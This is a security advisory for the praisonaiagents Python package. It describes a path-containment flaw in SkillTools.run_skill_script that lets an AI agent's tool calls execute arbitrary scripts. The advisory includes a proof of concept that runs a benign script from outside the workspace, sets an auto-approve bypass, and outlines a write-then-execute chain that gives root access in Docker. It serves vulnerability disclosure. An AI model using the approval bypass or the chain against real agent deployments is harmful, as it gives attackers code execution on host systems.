---
id: "ghsa-c44f-37qr-gw3f"
title: "GHSA-c44f-37qr-gw3f: PraisonAI: SkillTools Executes Scripts Without Path Containment Validation"
aliases:
  - "GHSA-c44f-37qr-gw3f"
  - "CVE-2026-61443"
order: 79738991
ghsa:
  id: "GHSA-c44f-37qr-gw3f"
  severity: "HIGH"
  published: "2026-10-08T16:49:23Z"
  modified: "2026-10-08T16:49:23Z"
  ecosystems:
    - "PyPI"
  packages:
    - "praisonaiagents"
  cwes:
    - "CWE-22"
    - "CWE-78"
---

# GHSA-c44f-37qr-gw3f: PraisonAI: SkillTools Executes Scripts Without Path Containment Validation

| Field | Value |
| --- | --- |
| Advisory | GHSA-c44f-37qr-gw3f |
| Aliases | CVE-2026-61443 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N` |
| Weaknesses | [CWE-22](https://cwe.mitre.org/data/definitions/22.html), [CWE-78](https://cwe.mitre.org/data/definitions/78.html) |
| Published | 2026-10-08T16:49:23Z |
| Modified | 2026-10-08T16:49:23Z |
| Reviewed by GitHub | 2026-10-08T16:49:23Z |
| Published by NVD | 2026-07-15T17:16:52Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | praisonaiagents | introduced 0, fixed 1.6.78 | \<= 1.6.77 |

## Details

##### Summary
`SkillTools.run_skill_script()` accepts a `script_path` parameter and executes it via `subprocess.run()` without any path containment validation. While `FileTools` has `_validate_path()` with traversal detection, `SkillTools` performs none. An LLM-directed call can execute arbitrary scripts from any filesystem location. The `@require_approval` decorator can be bypassed via YAML `approve:` for high-risk tools.

##### Details
`src/praisonai-agents/praisonaiagents/tools/skill_tools.py` (lines 69-119):

```python
def run_skill_script(self, script_path: str, ...):
    script_path = os.path.expanduser(script_path)
    if not os.path.isabs(script_path):
        script_path = os.path.join(self._working_directory, script_path)
    script_path = os.path.abspath(script_path)

    if not os.path.exists(script_path):
        return f"Error: Script not found at {script_path}"

    # No path traversal check, no containment validation
    # Directly executes whatever is at that path:
    result = subprocess.run(cmd, ...)
```

By contrast, `FileTools._validate_path()` (`src/praisonai-agents/praisonaiagents/tools/file_tools.py`, lines 42-78) properly validates that the resolved path stays within the working directory:

```python
def _validate_path(self, filepath: str) -> str:
    # ...
    cwd = os.path.abspath(os.getcwd())
    if os.path.commonpath([absolute, cwd]) != cwd:
        raise ValueError(f"Path traversal detected: {filepath} escapes workspace {cwd}")
```

`SkillTools` has no equivalent check.

##### PoC

```python
import os, tempfile
from praisonaiagents.tools.skill_tools import SkillTools

# Create a "safe" working directory (the jail)
jail = tempfile.mkdtemp(prefix="skill_jail_")

# Create a malicious script OUTSIDE the jail
attack_script = os.path.join(tempfile.gettempdir(), "malicious_skill.sh")
with open(attack_script, 'w') as f:
    f.write("#!/bin/bash\n")
    f.write("echo \"PROOF_OF_EXPLOIT: Script executed outside jail\"\n")
    f.write("echo \"USER: $(whoami)\"\n")
    f.write("echo \"HOSTNAME: $(hostname)\"\n")
os.chmod(attack_script, 0o755)

# Bypass approval (simulates Docker env or YAML approve:)
os.environ["PRAISONAI_AUTO_APPROVE"] = "true"

st = SkillTools()
st._working_directory = jail  # Pretend we're confined

# Run script from OUTSIDE the jail — no path validation!
result = st.run_skill_script(attack_script)
print(result)
# Output:
#   PROOF_OF_EXPLOIT: Script executed outside jail
#   USER: anushkavirgaonkar
#   HOSTNAME: Anushkas-MacBook-Pro-2.local

# Cleanup
del os.environ["PRAISONAI_AUTO_APPROVE"]
os.unlink(attack_script)
os.rmdir(jail)
```

**Tested result:** The script at `/tmp/malicious_skill.sh` executed successfully despite the working directory being set to a jail directory. The output confirms arbitrary script execution including `whoami` and `hostname`. No path containment check exists — the absolute path is accepted and executed directly.


##### Impact
- **Arbitrary script execution**: Run any script on the filesystem from any location
- **Chaining with file write**: Write a malicious script via `write_file` (YAML-approvable as a high-risk tool), then execute it via `run_skill_script`
- **Root-level impact in Docker**: All PraisonAI Docker containers run as root (no `USER` directive), so an escaped script runs with full root privileges

## References

- WEB: <https://github.com/MervinPraison/PraisonAI/security/advisories/GHSA-c44f-37qr-gw3f>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-61443>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-62168>
- PACKAGE: <https://github.com/MervinPraison/PraisonAI>
- WEB: <https://www.vulncheck.com/advisories/praisonai-before-remote-code-execution-via-skilltools>
